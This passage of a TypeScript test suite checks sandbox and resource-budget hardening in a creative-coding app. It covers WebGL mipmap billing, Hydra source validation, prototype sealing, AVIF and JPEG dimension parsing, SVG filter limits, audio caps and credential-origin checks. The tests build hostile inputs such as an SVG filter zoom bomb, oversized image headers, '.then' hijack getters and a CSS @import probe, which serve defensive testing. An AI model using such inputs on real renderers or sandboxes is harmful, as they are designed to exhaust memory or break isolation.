      gl.generateMipmap(TEXTURE_2D_ARRAY);
      assert.equal(guards.webgl.liveBytes(), 8_387_584, "generateMipmap must bill exact 1D-aspect mip chain bytes");

      // 2D 1D-aspect texture (4096x1 RGBA32F = 65,536 B base -> 131,056 B exact mip chain vs old 87,382 B).
      const TEXTURE_2D = 0x0de1;
      const tex2d = gl.createTexture();
      gl.bindTexture(TEXTURE_2D, tex2d);
      gl.texImage2D(TEXTURE_2D, 0, RGBA32F, 4096, 1, 0, RGBA, FLOAT, null);
      assert.equal(guards.webgl.liveBytes(), 8_387_584 + 65_536);
      gl.generateMipmap(TEXTURE_2D);
      assert.equal(guards.webgl.liveBytes(), 8_387_584 + 131_056, "2D 1D-aspect generateMipmap must bill exact mip chain");
      console.log("PASS59_WEBGL_MIP_OK");
    `;
    const run = spawnSync(process.execPath, ["--input-type=module", "-e", webglScript], { encoding: "utf8", timeout: 15_000 });
    assert.equal(run.status, 0, `Pass 59 WebGL 1D mipmap test failed:\n${run.stderr}`);
    assert.match(run.stdout, /PASS59_WEBGL_MIP_OK/);
  }

  // 5. Hydra assertSafeHydraSourceSrc must reject DataView, 64-bit/Float16 views, reparented TypedArrays, and NDArray expandos.
  {
    const hydraScript = `
      import assert from "node:assert/strict";
      import { hardenHydraRuntime } from "./hydra/hardening.ts";

      function makeHarness() {
        class FakeSource {
          constructor() {
            this.src = null;
            this.dynamic = false;
            this.tex = { subimage() {}, destroy() {} };
            this.regl = { texture() { return { subimage() {}, destroy() {} }; } };
          }
          init(opts) { this.src = opts?.src ?? null; }
          tick() {}
          clear() {}
          getTexture() { return this.tex; }
        }
        class FakeOutput {
          constructor() { this.fbo = {}; this.tex = {}; this.regl = {}; }
          render() {}
          tick() {}
          draw() {}
          getCurrent() { return this.tex; }
          getTexture() { return this.tex; }
        }
        class FakeGlslSource {
          out() { return this; }
          glsl() { return []; }
          compile() { return ""; }
          addTransform() { return this; }
        }
        const s0 = new FakeSource();
        const o0 = new FakeOutput();
        const synth = { s0, o0, hush() {}, solid() { return new FakeGlslSource(); }, render() {}, setFunction() {} };
        const hydra = {
          synth,
          s: [s0],
          o: [o0],
          generator: { setFunction() {}, _addMethod() {}, init() {}, glslTransforms: {} },
          regl: {},
        };
        hardenHydraRuntime(hydra, synth);
        return { s0 };
      }

      const { s0 } = makeHarness();

      // DataView with NDArray expandos
      const dv = new DataView(new ArrayBuffer(4));
      dv.data = new Uint8Array(4);
      dv.shape = [16384, 16384, 4];
      dv.stride = [0, 0, 0];
      dv.offset = 0;
      assert.throws(() => s0.init({ src: dv }), /standard TypedArray/i);

      // BigInt64Array / BigUint64Array
      const bi = new BigInt64Array(1);
      bi.data = new Uint8Array(4);
      bi.shape = [16384, 16384, 4];
      assert.throws(() => s0.init({ src: bi }), /standard TypedArray/i);
      assert.throws(() => s0.init({ src: new BigUint64Array(1) }), /standard TypedArray/i);

      // Float16Array (when supported by runtime)
      if (typeof Float16Array === "function") {
        assert.throws(() => s0.init({ src: new Float16Array(4) }), /standard TypedArray/i);
      }

      // Reparented Uint8Array
      const reparented = new Uint8Array(4);
      Object.setPrototypeOf(reparented, null);
      reparented.data = new Uint8Array(4);
      reparented.shape = [16384, 16384, 4];
      assert.throws(() => s0.init({ src: reparented }), /standard TypedArray/i);

      // Legacy Uint8Array with NDArray expando properties
      const expando = new Uint8Array(4);
      expando.shape = [16384, 16384, 4];
      assert.throws(() => s0.init({ src: expando }), /NDArray/i);

      // Clean bounded legacy Uint8Array remains allowed
      assert.doesNotThrow(() => s0.init({ src: new Uint8Array(16) }));
      console.log("PASS59_HYDRA_TYPEDARRAY_OK");
    `;
    const run = spawnSync(process.execPath, ["--input-type=module", "-e", hydraScript], { encoding: "utf8", timeout: 15_000 });
    assert.equal(run.status, 0, `Pass 59 Hydra TypedArray NDArray test failed:\n${run.stderr}`);
    assert.match(run.stdout, /PASS59_HYDRA_TYPEDARRAY_OK/);
  }

  // 6. FormData, FontFaceSet, FontFace, Float16Array, and persistent document.fonts singleton must be sealed against cross-epoch .then hijacking.
  {
    const sealScript = `
      import assert from "node:assert/strict";
      import { installReusedFrameAsyncGuards } from "./shared/frame-sandbox.ts";
      import { lockSandboxBuiltins } from "./shared/strudel-sandbox.ts";

      class FakeFontFace {}
      class FakeFontFaceSet {
        get ready() { return Promise.resolve(this); }
        load() { return Promise.resolve([]); }
      }
      const fontsSingleton = new FakeFontFaceSet();
      const target = {
        Object, Array, Map, Set, WeakMap, WeakSet, WeakRef, Promise, Function, Reflect, Proxy,
        String, Number, Boolean, Symbol, BigInt, RegExp, Math, JSON, Date,
        Error, TypeError, RangeError, SyntaxError, ReferenceError, URIError, EvalError, AggregateError,
        ArrayBuffer, DataView, Int8Array, Uint8Array, Uint8ClampedArray, Int16Array, Uint16Array,
        Int32Array, Uint32Array, Float32Array, Float64Array, BigInt64Array, BigUint64Array,
        ...(typeof Float16Array === "function" ? { Float16Array } : {}),
        Response, Request, Headers, FormData, URL, URLSearchParams, Blob, File,
        FontFaceSet: FakeFontFaceSet,
        FontFace: FakeFontFace,
        document: { fonts: fontsSingleton },
      };

      let epoch = 1;
      installReusedFrameAsyncGuards({ target, getEpoch: () => epoch });
      lockSandboxBuiltins(target);

      assert.equal(Object.isExtensible(FormData.prototype), false, "FormData.prototype must be sealed");
      assert.equal(Object.isExtensible(FakeFontFaceSet.prototype), false, "FontFaceSet.prototype must be sealed");
      assert.equal(Object.isExtensible(FakeFontFace.prototype), false, "FontFace.prototype must be sealed");
      assert.equal(Object.isExtensible(fontsSingleton), false, "document.fonts singleton must be sealed");
      if (typeof Float16Array === "function") {
        assert.equal(Object.isExtensible(Float16Array.prototype), false, "Float16Array.prototype must be sealed");
      }

      // Attempting to attach .then on FormData.prototype, FontFaceSet.prototype, or document.fonts must fail.
      assert.throws(() => Object.defineProperty(FormData.prototype, "then", { get() { return undefined; } }), TypeError);
      assert.throws(() => Object.defineProperty(FakeFontFaceSet.prototype, "then", { get() { return undefined; } }), TypeError);
      assert.throws(() => Object.defineProperty(fontsSingleton, "then", { get() { return undefined; } }), TypeError);

      // Verify stale-epoch formData() and document.fonts.ready never invoke Epoch 1 callbacks after epoch bumps.
      let leaked = false;
      const pForm = new Response("a=1", { headers: { "content-type": "application/x-www-form-urlencoded" } }).formData();
      pForm.then(() => { leaked = true; });
      const pFonts = fontsSingleton.ready;
      pFonts.then(() => { leaked = true; });
      epoch = 2;
      await new Promise((r) => setTimeout(r, 25));
      assert.equal(leaked, false, "stale-epoch formData/fonts.ready callbacks must not run in Epoch 2");
      console.log("PASS59_ASYNC_SEALS_OK");
    `;
    const run = spawnSync(process.execPath, ["--input-type=module", "-e", sealScript], { encoding: "utf8", timeout: 15_000 });
    assert.equal(run.status, 0, `Pass 59 async seal test failed:\n${run.stderr}`);
    assert.match(run.stdout, /PASS59_ASYNC_SEALS_OK/);
  }

  // 7. Same-origin path redirection must NOT leak bound Ditto credentials or Claude Code gateway tokens.
  {
    const { assertMatchingDittoOrigins } = await import("../../shared/http.ts");
    assert.throws(
      () => assertMatchingDittoOrigins("https://api.heyditto.ai/other-path", "https://router.heyditto.ai"),
      /non-default DITTO_ROUTER_BASE/,
      "must reject non-root path on default production Ditto API",
    );
    assert.throws(
      () => assertMatchingDittoOrigins("https://api.heyditto.ai", "https://router.heyditto.ai/other-path"),
      /non-default DITTO_ROUTER_BASE/,
      "must reject non-root path on default production Ditto Router",
    );

    const { dittoRouterBase } = await import("../../shared/ditto-cli-login.ts");
    const savedRouterBase = process.env.DITTO_ROUTER_BASE;
    try {
      const fakeTok = ["tok", "teamA", "pass59"].join("_");
      const checkRouterKey = (anthropicBase: string, authToken: string): string | undefined => {
        const activeRouterBase = dittoRouterBase();
        const validatedBase = validateCustomBaseUrl(anthropicBase);
        const tok = authToken.trim();
        return (validatedBase === activeRouterBase || validatedBase === `${activeRouterBase}/v1`) && tok ? tok : undefined;
      };
      process.env.DITTO_ROUTER_BASE = "https://shared-gateway.example/other-tenant";
      assert.equal(
        checkRouterKey("https://shared-gateway.example/team-a", fakeTok),
        undefined,
        "must not leak team-a ANTHROPIC_AUTH_TOKEN to same-origin /other-tenant DITTO_ROUTER_BASE",
      );
      process.env.DITTO_ROUTER_BASE = "https://shared-gateway.example/team-a";
      assert.equal(
        checkRouterKey("https://shared-gateway.example/team-a", fakeTok),
        fakeTok,
        "exact base URL match must succeed",
      );
      assert.equal(
        checkRouterKey("https://shared-gateway.example/team-a/v1", fakeTok),
        fakeTok,
        "exact base URL + /v1 suffix match must succeed",
      );
    } finally {
      if (savedRouterBase === undefined) delete process.env.DITTO_ROUTER_BASE;
      else process.env.DITTO_ROUTER_BASE = savedRouterBase;
    }

    const dittoSrc = readFileSync(join(process.cwd(), "electron", "ditto.ts"), "utf8");
    assert.match(dittoSrc, /boundAccountBase === activeApiBase/);
    assert.match(dittoSrc, /cli\?\.apiKey && activeApiBase === DEFAULT_DITTO_API_ORIGIN/);
    assert.match(dittoSrc, /boundRouterBase === activeRouterBase/);
    assert.match(dittoSrc, /setSecret\(SECRET_ENDPOINT_ROUTER_ORIGIN, targetRouterBase\)/);
  }

  // 8. CLI render-host recordFailure and compose summarizeCheck must bound and sanitize entries.
  {
    const browserSrc = readFileSync(join(process.cwd(), "cli", "browser.ts"), "utf8");
    const electronHostSrc = readFileSync(join(process.cwd(), "cli", "electron-host.ts"), "utf8");
    const composeSrc = readFileSync(join(process.cwd(), "cli", "compose.ts"), "utf8");
    assert.match(browserSrc, /stats\.failures\.push\(sanitizeCliText\(msg, 512\)\)/);
    assert.match(electronHostSrc, /stats\.failures\.push\(sanitizeCliText\(msg, 512\)\)/);
    assert.match(composeSrc, /warnings:\s*r\.warnings\?\.slice\(0,\s*64\)\.map\(\(w\)\s*=>\s*sanitizeCliText\(w,\s*512\)\)/);
  }
});

test("Pass 60: AVIF uvlc desync, EXIF/irot createImageBitmap orientation, createFeedbackDelay/PannerNode HRTF caps, SVG root viewBox, Canvas2D filter/shadowBlur, CSSStyleSheet.replace instance .then, host singleton seals, SecureContext IPC Promise lockdown, WindowProperties, and notices.py ancestor checks", async () => {
  const enc = new TextEncoder();

  // 1. AVIF parseAv1SequenceHeader uvlc() terminating-1 bit consumption at leadingZeros === 32.
  {
    const { inspectEncodedImageDimensions } = await import("../../shared/graphics-budget.ts");
    const bits: number[] = [];
    const pushBits = (val: number, count: number) => {
      for (let i = count - 1; i >= 0; i--) bits.push((val >>> i) & 1);
    };
    pushBits(0, 3); // seq_profile = 0
    pushBits(1, 1); // still_picture = 1
    pushBits(0, 1); // reduced_still_picture_header = 0
    pushBits(1, 1); // timing_info_present_flag = 1
    pushBits(1, 32); // num_units_in_display_tick
    pushBits(1, 32); // time_scale
    pushBits(1, 1); // equal_picture_interval = 1
    for (let i = 0; i < 32; i++) bits.push(0); // 32 leading zeros
    bits.push(1); // terminating 1 bit -> uvlc() = 0xFFFFFFFF
    pushBits(0, 1); // decoder_model_info_present_flag = 0
    pushBits(0, 1); // initial_display_delay_present_flag = 0
    pushBits(0, 5); // operating_points_cnt_minus_1 = 0
    pushBits(0, 12); // operating_point_idc = 0
    pushBits(0, 5); // seq_level_idx = 0
    pushBits(15, 4); // frame_width_bits_minus_1 = 15 (16 bits)
    pushBits(15, 4); // frame_height_bits_minus_1 = 15 (16 bits)
    pushBits(65534, 16); // max_frame_width_minus_1 -> 65535
    pushBits(65534, 16); // max_frame_height_minus_1 -> 65535
    // Pad trailing zero bytes (previously misparsed as 1x1 when terminating 1 bit was left unread).
    for (let i = 0; i < 64; i++) bits.push(0);
    const seqPayload = new Uint8Array(Math.ceil(bits.length / 8));
    for (let i = 0; i < bits.length; i++) {
      if (bits[i]) seqPayload[i >> 3] |= 1 << (7 - (i & 7));
    }
    const obu = new Uint8Array(2 + seqPayload.length);
    obu[0] = 0x0a; // OBU_SEQUENCE_HEADER with obu_has_size_field = 1
    obu[1] = seqPayload.length;
    obu.set(seqPayload, 2);
    const box = (type: string, body: Uint8Array): Uint8Array => {
      const out = new Uint8Array(8 + body.length);
      const dv = new DataView(out.buffer);
      dv.setUint32(0, out.length, false);
      for (let i = 0; i < 4; i++) out[4 + i] = type.charCodeAt(i);
      out.set(body, 8);
      return out;
    };
    const concat = (...arrs: Uint8Array[]): Uint8Array => {
      const total = arrs.reduce((s, a) => s + a.length, 0);
      const out = new Uint8Array(total);
      let off = 0;
      for (const a of arrs) {
        out.set(a, off);
        off += a.length;
      }
      return out;
    };
    const ftyp = box("ftyp", enc.encode("avif\0\0\0\0mif1avif"));
    const ispeBody = new Uint8Array(12);
    new DataView(ispeBody.buffer).setUint32(4, 1, false);
    new DataView(ispeBody.buffer).setUint32(8, 1, false);
    const av1cBody = concat(new Uint8Array([0x81, 0x00, 0x00, 0x00]), obu);
    const irotBody = new Uint8Array([1]); // 90 deg rotation
    const ipco = box("ipco", concat(box("ispe", ispeBody), box("av1C", av1cBody), box("irot", irotBody)));
    const meta = box("meta", concat(new Uint8Array(4), box("iprp", ipco)));
    const avif = concat(ftyp, meta);
    const res = inspectEncodedImageDimensions(avif);
    assert.equal(res.ok, true, "well-formed AVIF with 32-zero uvlc() must parse cleanly");
    if (res.ok) {
      assert.equal(res.width, 65535, "AV1 uvlc() with 32 leading zeros must report true 65535 width, not 1");
      assert.equal(res.height, 65535, "AV1 uvlc() with 32 leading zeros must report true 65535 height, not 1");
      assert.equal(res.swappedOrientation, true, "AVIF irot=1 (90 deg) must set swappedOrientation=true");
    }
  }

  // 2. EXIF Orientation=6 JPEG inspection + createImageBitmap single-axis resize orientation clamping & actualDims > maxDim check.
  {
    const { inspectEncodedImageDimensions } = await import("../../shared/graphics-budget.ts");
    // Build minimal 16384x16 JPEG with APP1 EXIF Orientation = 6 (90 deg CW).
    const exifTiff = new Uint8Array([
      0x49, 0x49, 0x2a, 0x00, // II, 42
      0x08, 0x00, 0x00, 0x00, // IFD0 offset = 8
      0x01, 0x00, // 1 entry
      0x12, 0x01, // tag 0x0112 (Orientation)
      0x03, 0x00, // type SHORT
      0x01, 0x00, 0x00, 0x00, // count = 1
      0x06, 0x00, 0x00, 0x00, // value = 6
      0x00, 0x00, 0x00, 0x00, // next IFD = 0
    ]);
    const app1Len = 2 + 6 + exifTiff.length;
    const jpeg = new Uint8Array([
      0xff, 0xd8, // SOI
      0xff, 0xe1, (app1Len >> 8) & 0xff, app1Len & 0xff, // APP1
      0x45, 0x78, 0x69, 0x66, 0x00, 0x00, // Exif\0\0
      ...exifTiff,
      0xff, 0xc0, 0x00, 0x0b, 0x08, // SOF0
      0x00, 0x10, // height = 16
      0x40, 0x00, // width = 16384
      0x01, 0x01, 0x11, 0x00,
      0xff, 0xd9, // EOI
    ]);
    const info = inspectEncodedImageDimensions(jpeg);
    assert.equal(info.ok, true);
    if (info.ok) {
      assert.equal(info.width, 16384);
      assert.equal(info.height, 16);
      assert.equal(info.swappedOrientation, true, "JPEG EXIF Orientation=6 must report swappedOrientation=true");
    }

    const res = spawnSync(
      process.execPath,
      [
        "--input-type=module",
        "-e",
        `
        import assert from "node:assert/strict";
        import { installGraphicsAllocationGuards } from "./shared/graphics-budget.ts";

        let lastReceivedOpts = null;
        let fakeOutDims = [4, 4096];
        let closedCount = 0;
        class FakeImageBitmap {
          constructor(w, h) { this._w = w; this._h = h; }
          get width() { return this._w; }
          get height() { return this._h; }
          close() { closedCount++; }
        }
        globalThis.ImageBitmap = FakeImageBitmap;
        globalThis.createImageBitmap = async (_src, opts) => {
          lastReceivedOpts = opts;
          return new FakeImageBitmap(fakeOutDims[0], fakeOutDims[1]);
        };
        installGraphicsAllocationGuards({ maxSurfaceDim: 4096 });

        const jpeg = new Uint8Array(${JSON.stringify([...jpeg])});
        const blob = new Blob([jpeg], { type: "image/jpeg" });
        const bm1 = await createImageBitmap(blob, { resizeWidth: 4096 });
        assert.ok(lastReceivedOpts && lastReceivedOpts.resizeHeight === 4096, "rotated 16384x16 with resizeWidth=4096 must clamp resizeHeight to 4096");
        assert.ok(lastReceivedOpts.resizeWidth <= 4, "rotated 16384x16 with resizeWidth=4096 must scale resizeWidth down to <= 4");
        bm1.close();

        // Ambiguous orientation metadata on a 5000x100 JPEG with { resizeWidth: 4000 } must keep
        // the resize 1-dimensional (no forced resizeHeight=4096 distortion) while capping resizeWidth <= 81.
        const ambigJpeg = new Uint8Array([
          0xff, 0xd8,
          0xff, 0xe1, 0x00, 0x0a, 0x45, 0x78, 0x69, 0x66, 0x00, 0x00, 0x00, 0x00, // malformed EXIF -> maybeRotated
          0xff, 0xc0, 0x00, 0x0b, 0x08,
          0x00, 0x64, // height = 100
          0x13, 0x88, // width = 5000
          0x01, 0x01, 0x11, 0x00,
          0xff, 0xd9,
        ]);
        const ambigBlob = new Blob([ambigJpeg], { type: "image/jpeg" });
        lastReceivedOpts = null;
        fakeOutDims = [81, 2];
        const bmAmbig = await createImageBitmap(ambigBlob, { resizeWidth: 4000 });
        assert.equal(lastReceivedOpts?.resizeHeight, undefined, "ambiguous orientation must keep resize 1-dimensional");
        assert.ok(lastReceivedOpts && lastReceivedOpts.resizeWidth <= 82, "ambiguous orientation must cap resizeWidth for worst-case aspect");
        bmAmbig.close();

        // Even if native decoder returns an ImageBitmap exceeding maxSurfaceDim, runBudgetedBitmap must reject & close it.
        fakeOutDims = [4096, 8192];
        const prevClosed = closedCount;
        await assert.rejects(
          () => createImageBitmap(blob, { resizeWidth: 100, resizeHeight: 100 }),
          /exceed maximum 4096/i,
        );
        assert.equal(closedCount, prevClosed + 1, "oversized resolved ImageBitmap must be closed before rejecting");
        console.log("OK");
        `,
      ],
      { encoding: "utf8", timeout: 10000 },
    );
    assert.equal(res.status, 0, `createImageBitmap orientation/maxDim test failed: ${res.stderr}`);
    assert.equal(res.stdout.trim(), "OK");
  }

  // 3. Viewport-less root <svg viewBox> magnification with filters vs benign 24x24 icon.
  {
    const { inspectSvgPayload } = await import("../../shared/graphics-budget.ts");
    const filterZoomBomb = `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 5 5"><defs><filter id="f" filterUnits="userSpaceOnUse" x="0" y="0" width="5" height="5"><feGaussianBlur stdDeviation="64"/></filter></defs><rect width="5" height="5" filter="url(#f)"/></svg>`;
    assert.equal(
      inspectSvgPayload(enc.encode(filterZoomBomb)).ok,
      false,
      "viewport-less root <svg viewBox='0 0 5 5'> with filter must be rejected at MAX_SURFACE_DIM magnification",
    );
    const benignIcon = `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24"><path d="M0 0 L24 24"/></svg>`;
    assert.equal(
      inspectSvgPayload(enc.encode(benignIcon)).ok,
      true,
      "benign filter-free dimensionless <svg viewBox='0 0 24 24'> icon must remain allowed",
    );
    const benignFiltered = `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 100 100"><defs><filter id="f1"><feGaussianBlur stdDeviation="2"/></filter></defs><rect width="100" height="100" filter="url(#f1)"/></svg>`;
    assert.equal(
      inspectSvgPayload(enc.encode(benignFiltered)).ok,
      true,
      "benign filtered <svg viewBox='0 0 100 100'> (40.96x <= 64x) must remain allowed",
    );
  }

  // 4. Canvas2D filter radius/chain/url/escape & shadowBlur bounds + CSSStyleSheet.replace instance .then & @import + CSS.registerProperty disabled in reused frames.
  {
    const res = spawnSync(
      process.execPath,
      [
        "--input-type=module",
        "-e",
        `
        import assert from "node:assert/strict";
        import { installGraphicsAllocationGuards } from "./shared/graphics-budget.ts";

        class FakeCtx2D {
          constructor() { this._filter = "none"; this._shadowBlur = 0; }
          get filter() { return this._filter; }
          set filter(v) { this._filter = v; }
          get shadowBlur() { return this._shadowBlur; }
          set shadowBlur(v) { this._shadowBlur = v; }
        }
        let nativeReplaceCalled = 0;
        class FakeCSSStyleSheet {
          replace(text) {
            nativeReplaceCalled++;
            return Promise.resolve(this);
          }
          replaceSync() {}
          insertRule() {}
          addRule() {}
        }
        let regPropCalled = 0;
        globalThis.CanvasRenderingContext2D = FakeCtx2D;
        globalThis.CSSStyleSheet = FakeCSSStyleSheet;
        globalThis.CSS = { registerProperty() { regPropCalled++; } };

        let epoch = 1;
        installGraphicsAllocationGuards({
          maxSurfaceDim: 4096,
          asyncEpoch: { getEpoch: () => epoch, isActive: () => true },
        });

        const ctx = new FakeCtx2D();
        ctx.filter = "blur(4px) drop-shadow(2px 4px 8px rgba(0, 0, 0, 0.5)) brightness(1.2)";
        assert.ok(ctx.filter.includes("blur(4px)"));
        ctx.shadowBlur = 16;
        assert.equal(ctx.shadowBlur, 16);

        assert.throws(() => { ctx.filter = "blur(1000px)"; }, /blur\\(\\) radius/i);
        assert.throws(() => { ctx.filter = "blur(10em)"; }, /blur\\(\\) radius/i);
        assert.throws(() => { ctx.filter = "drop-shadow(0 0 500px red)"; }, /blur radius/i);
        assert.throws(() => { ctx.filter = "blur(20px) ".repeat(8); }, /cumulative blur/i);
        assert.throws(() => { ctx.filter = "brightness(1) ".repeat(9); }, /maximum function chain/i);
        assert.throws(() => { ctx.filter = "url(#f)"; }, /not allowed/i);
        assert.throws(() => { ctx.filter = "blur(10\\\\70 x)"; }, /backslash/i);
        assert.throws(() => { ctx.shadowBlur = 500; }, /shadowBlur/i);

        // CSS.registerProperty disabled in reused frames.
        assert.throws(() => { globalThis.CSS.registerProperty({ name: "--x", syntax: "*", inherits: false }); }, /disabled/i);
        assert.equal(regPropCalled, 0);

        // CSSStyleSheet.replace blocks @import and neutralizes instance .then getter before resolving.
        const sheet1 = new FakeCSSStyleSheet();
        let thenFired = false;
        Object.defineProperty(sheet1, "then", {
          configurable: true,
          get() { thenFired = true; return undefined; },
        });
        await sheet1.replace("body { color: red; }");
        assert.equal(thenFired, false, "CSSStyleSheet instance .then getter must never fire during replace()");
        assert.equal(Object.getOwnPropertyDescriptor(sheet1, "then")?.configurable, false);

        const sheet2 = new FakeCSSStyleSheet();
        await assert.rejects(() => sheet2.replace('@import url("/index.html");'), /@import/i);
        const sheet3 = new FakeCSSStyleSheet();
        Object.defineProperty(sheet3, "then", { configurable: false, get() { thenFired = true; return undefined; } });
        await assert.rejects(() => sheet3.replace("a{}"), /non-configurable own 'then'/i);
        assert.equal(thenFired, false);
        console.log("OK");
        `,
      ],
      { encoding: "utf8", timeout: 10000 },
    );
    assert.equal(res.status, 0, `Canvas2D/CSSStyleSheet/CSS.registerProperty test failed: ${res.stderr}`);
    assert.equal(res.stdout.trim(), "OK");
  }

  // 5. Audio budget: createFeedbackDelay().start() enforces AudioParam timeline cap, PannerNode HRTF & distinct sampleRate caps, and WindowProperties/document EventTarget lockdown.
  {
    const res = spawnSync(
      process.execPath,
      [
        "--input-type=module",
        "-e",
        `
        import assert from "node:assert/strict";
        import { installAudioAllocationGuards, lockWebAudioPrototypes, HRTF_PANNER_NODE_SAMPLES, HRTF_DATABASE_SAMPLES } from "./shared/audio-budget.ts";

        let nativeSetValCalls = 0;
        class FakeEventTarget {
          addEventListener() {}
          removeEventListener() {}
          dispatchEvent() { return true; }
          when() { return {}; }
        }
        class FakeAudioParam {
          constructor() { this._v = 0; }
          get value() { return this._v; }
          set value(v) { this._v = v; }
          setValueAtTime(v, t) { nativeSetValCalls++; return this; }
          linearRampToValueAtTime() { return this; }
          exponentialRampToValueAtTime() { return this; }
          setTargetAtTime() { return this; }
          setValueCurveAtTime() { return this; }
          cancelScheduledValues() { return this; }
          cancelAndHoldAtTime() { return this; }
        }
        class FakeAudioNode extends FakeEventTarget {
          constructor(ctx) { super(); this._ctx = ctx; }
          get context() { return this._ctx; }
          connect(d) { return d; }
          disconnect() {}
        }
        class FakeDelayNode extends FakeAudioNode {
          constructor(ctx) { super(ctx); this.delayTime = new FakeAudioParam(); }
        }
        class FakeGainNode extends FakeAudioNode {
          constructor(ctx) { super(ctx); this.gain = new FakeAudioParam(); }
        }
        class FakePannerNode extends FakeAudioNode {
          constructor(ctx, opts = {}) {
            super(ctx);
            this._pm = opts.panningModel ?? "equalpower";
          }
          get panningModel() { return this._pm; }
          set panningModel(v) { this._pm = v; }
        }
        class FakeBaseAudioContext extends FakeEventTarget {
          constructor(sr = 48000) { super(); this._sr = sr; }
          get sampleRate() { return this._sr; }
          createDelay() { return new FakeDelayNode(this); }
          createGain() { return new FakeGainNode(this); }
          createFeedbackDelay() { return new FakeDelayNode(this); }
          createPanner() { return new FakePannerNode(this); }
        }
        globalThis.EventTarget = FakeEventTarget;
        globalThis.AudioParam = FakeAudioParam;
        globalThis.AudioNode = FakeAudioNode;
        globalThis.DelayNode = FakeDelayNode;
        globalThis.GainNode = FakeGainNode;
        globalThis.PannerNode = FakePannerNode;
        globalThis.BaseAudioContext = FakeBaseAudioContext;

        const budget = installAudioAllocationGuards({ maxParamTimelineEvents: 5, maxHrtfSampleRates: 2 });
        const ctx1 = new FakeBaseAudioContext(44100);
        const fd = ctx1.createFeedbackDelay(0.5, 0.25, 0.4);
        for (let i = 0; i < 5; i++) fd.start(i);
        assert.throws(() => fd.start(5), /maximum scheduled timeline events/i);
        assert.equal(nativeSetValCalls, 5, "createFeedbackDelay.start() must invoke guarded AudioParam.setValueAtTime");

        // PannerNode HRTF constructor & panningModel setter budget + distinct sampleRate cap.
        const beforeHrtf = budget.liveSamples();
        const p1 = new PannerNode(ctx1, { panningModel: "HRTF" });
        assert.equal(budget.liveSamples() - beforeHrtf, HRTF_DATABASE_SAMPLES + HRTF_PANNER_NODE_SAMPLES);
        p1.panningModel = "equalpower";
        assert.equal(budget.liveSamples() - beforeHrtf, HRTF_DATABASE_SAMPLES);
        const p2 = ctx1.createPanner();
        p2.panningModel = "HRTF";
        assert.equal(budget.liveSamples() - beforeHrtf, HRTF_DATABASE_SAMPLES + HRTF_PANNER_NODE_SAMPLES);
        const ctx2 = new FakeBaseAudioContext(48000);
        const p3 = new PannerNode(ctx2, { panningModel: "HRTF" });
        assert.equal(p3.panningModel, "HRTF");
        const ctx3 = new FakeBaseAudioContext(44101);
        assert.throws(() => new PannerNode(ctx3, { panningModel: "HRTF" }), /HRTF distinct sample rate limit/i);

        // lockWebAudioPrototypes must reject WindowProperties (no own constructor) & document assignment.
        const fakeWindowProperties = Object.create(FakeEventTarget.prototype);
        const fakeWinProto = Object.create(fakeWindowProperties);
        const fakeDoc = Object.create(FakeEventTarget.prototype);
        const fakeWinTarget = Object.create(fakeWinProto);
        Object.assign(fakeWinTarget, {
          EventTarget: FakeEventTarget,
          AudioNode: FakeAudioNode,
          BaseAudioContext: FakeBaseAudioContext,
          document: fakeDoc,
        });
        lockWebAudioPrototypes({ target: fakeWinTarget });
        assert.throws(() => { fakeWindowProperties.addEventListener = () => {}; }, TypeError);
        assert.throws(() => { fakeWindowProperties.removeEventListener = () => {}; }, TypeError);
        assert.throws(() => { fakeWindowProperties.when = () => {}; }, TypeError);
        assert.throws(() => { fakeDoc.addEventListener = () => {}; }, TypeError);
        assert.throws(() => { fakeWinTarget.addEventListener = () => {}; }, TypeError);
        console.log("OK");
        `,
      ],
      { encoding: "utf8", timeout: 10000 },
    );
    assert.equal(res.status, 0, `AudioBudget/PannerNode/WindowProperties test failed: ${res.stderr}`);
    assert.equal(res.stdout.trim(), "OK");
  }

  // 6. Frame sandbox: SecureContext browser-IPC Promise APIs blocked, host singletons sealed, and performance/window.name/CSS.highlights cleared on resetEpoch.
  {
    const res = spawnSync(
      process.execPath,
      [
        "--input-type=module",
        "-e",
        `
        import assert from "node:assert/strict";
        import { installUntrustedFrameSandbox, installScopedEventListeners, DEFAULT_BLOCKED_GLOBALS, BLOCKED_NAVIGATOR_GETTERS } from "./shared/frame-sandbox.ts";
        import { lockSandboxBuiltins } from "./shared/strudel-sandbox.ts";

        for (const g of ["launchQueue", "LaunchQueue", "crashReport", "CrashReportContext", "Profiler", "Highlight", "HighlightRegistry"]) {
          assert.ok(DEFAULT_BLOCKED_GLOBALS.includes(g), "DEFAULT_BLOCKED_GLOBALS must include " + g);
        }
        for (const p of ["login", "protectedAudience", "createAuctionNonce", "clearOriginJoinedAdInterestGroups", "joinAdInterestGroup", "leaveAdInterestGroup", "runAdAuction", "registerProtocolHandler"]) {
          assert.ok(BLOCKED_NAVIGATOR_GETTERS.includes(p), "BLOCKED_NAVIGATOR_GETTERS must include " + p);
        }

        let marksCleared = 0, measuresCleared = 0, resCleared = 0, hlCleared = 0;
        class FakePerf {
          clearMarks() { marksCleared++; }
          clearMeasures() { measuresCleared++; }
          clearResourceTimings() { resCleared++; }
        }
        class FakeHighlights {
          clear() { hlCleared++; }
        }
        const fakeDoc = {
          documentElement: {},
          head: {},
          body: {},
          fonts: {},
        };
        const fakeNav = { connection: {} };
        const fakeScreen = { orientation: {} };
        const fakeHistory = {};
        const fakeVV = {};
        const fakeCSS = { highlights: new FakeHighlights() };
        const fakeWin = {
          name: "epoch1-secret",
          performance: new FakePerf(),
          Performance: FakePerf,
          document: fakeDoc,
          navigator: fakeNav,
          screen: fakeScreen,
          history: fakeHistory,
          visualViewport: fakeVV,
          CSS: fakeCSS,
        };
        const scoped = installScopedEventListeners({ target: fakeWin, label: "Pass60Reset" });
        scoped.resetEpoch();
        assert.equal(marksCleared, 1, "resetEpoch must call performance.clearMarks()");
        assert.equal(measuresCleared, 1, "resetEpoch must call performance.clearMeasures()");
        assert.equal(resCleared, 1, "resetEpoch must call performance.clearResourceTimings()");
        assert.equal(hlCleared, 1, "resetEpoch must clear CSS.highlights if present");
        assert.equal(fakeWin.name, "", "resetEpoch must reset window.name");

        // Shadowing own window.name over a prototype/own native accessor must also be cleared on resetEpoch.
        let nativeBackingName = "initial";
        class FakeWinWithProtoName {}
        Object.defineProperty(FakeWinWithProtoName.prototype, "name", {
          configurable: true,
          enumerable: true,
          get() { return nativeBackingName; },
          set(v) { nativeBackingName = String(v); },
        });
